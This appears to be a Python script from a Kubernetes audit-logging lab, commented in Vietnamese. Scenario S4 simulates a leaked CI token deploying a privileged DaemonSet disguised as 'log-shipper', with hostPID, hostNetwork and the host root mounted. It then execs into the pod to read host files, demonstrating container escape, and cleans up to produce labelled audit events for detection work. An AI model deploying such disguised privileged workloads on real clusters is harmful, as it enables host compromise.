#!/usr/bin/env python3
"""S4 — Privileged DaemonSet / thoát ra host (mục 7, kịch bản 4).

Actor triển khai một DaemonSet có vẻ vô hại ("log-shipper" — tên hợp lý
giống công cụ thu log thật, KHÔNG đặt tên "attack-*"/"stratus-*" để tránh
model học theo tên object, mục 7.2) nhưng có hostPath=/ + hostPID +
hostNetwork + privileged=true: một khi pod lên, attacker có thể chroot vào
hệ thống file của node host qua hostPath, tương đương thoát container.

audit-policy.yaml ghi mức Request cho create/update/patch Pod/workload
(mục 3.1) nên các field privileged/hostPath/hostPID/hostNetwork này sẽ nằm
trong requestObject của sự kiện audit — đúng mục tiêu thiết kế để kịch bản
này quan sát được.

MITRE ATT&CK for Containers: T1610 (Deploy Container), T1611 (Escape to
Host).

Chạy: python3 s4_privileged_pod.py [--kubeconfig PATH] [--namespace shop-dev]
"""
import argparse
import time

from common import RunManifest, run_kubectl

KUBECONFIG_DEFAULT = "/srv/k8s-audit/kc/ci-deployer"
SOURCE_IP = "10.77.0.50"
DS_NAME = "log-shipper"

DAEMONSET_YAML = """apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: {name}
  namespace: {ns}
  labels: {{app: log-shipper}}
spec:
  selector:
    matchLabels: {{app: log-shipper}}
  template:
    metadata:
      labels: {{app: log-shipper}}
    spec:
      hostPID: true
      hostNetwork: true
      containers:
      - name: log-shipper
        image: busybox:1.36
        command: ["sh", "-c", "sleep 3600"]
        securityContext:
          privileged: true
        volumeMounts:
        - name: host-root
          mountPath: /host-root
      volumes:
      - name: host-root
        hostPath:
          path: /
          type: Directory
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--kubeconfig", default=KUBECONFIG_DEFAULT)
    ap.add_argument("--namespace", default="shop-dev")
    args = ap.parse_args()

    m = RunManifest(
        "s4-privileged-daemonset", ["T1610", "T1611"],
        actor="ci-deployer(leaked-token)", source_ip=SOURCE_IP, speed="normal",
    )
    m.mark("detonate_start")

    manifest = DAEMONSET_YAML.format(name=DS_NAME, ns=args.namespace)
    m.run(args.kubeconfig, ["apply", "-f", "-"], objects=[f"daemonset/{DS_NAME}"], input_text=manifest)
    time.sleep(8)  # chờ pod lên trước khi chứng minh thoát container

    rc, out, err, audit_ids = run_kubectl(
        args.kubeconfig,
        ["get", "pods", "-n", args.namespace, "-l", "app=log-shipper", "-o", "jsonpath={.items[0].metadata.name}"],
    )
    m.record(audit_ids)
    pod = out.strip()
    if pod:
        # Chứng minh thoát container: đọc một file chỉ có trên host qua hostPath,
        # không sửa/xoá gì trên host (chỉ đọc, giữ an toàn cho VPS lab).
        m.run_streaming(
            args.kubeconfig, ["exec", pod, "-n", args.namespace, "--", "sh", "-c",
                               "cat /host-root/etc/hostname; ls /host-root/root 2>/dev/null | head -5"],
            subresource="exec", namespace=args.namespace, name=pod,
        )

    m.mark("detonate_end")

    m.mark("cleanup_start")
    m.run(args.kubeconfig, ["delete", "daemonset", DS_NAME, "-n", args.namespace, "--ignore-not-found"])
    m.mark("cleanup_end")
    m.save()


if __name__ == "__main__":
    main()
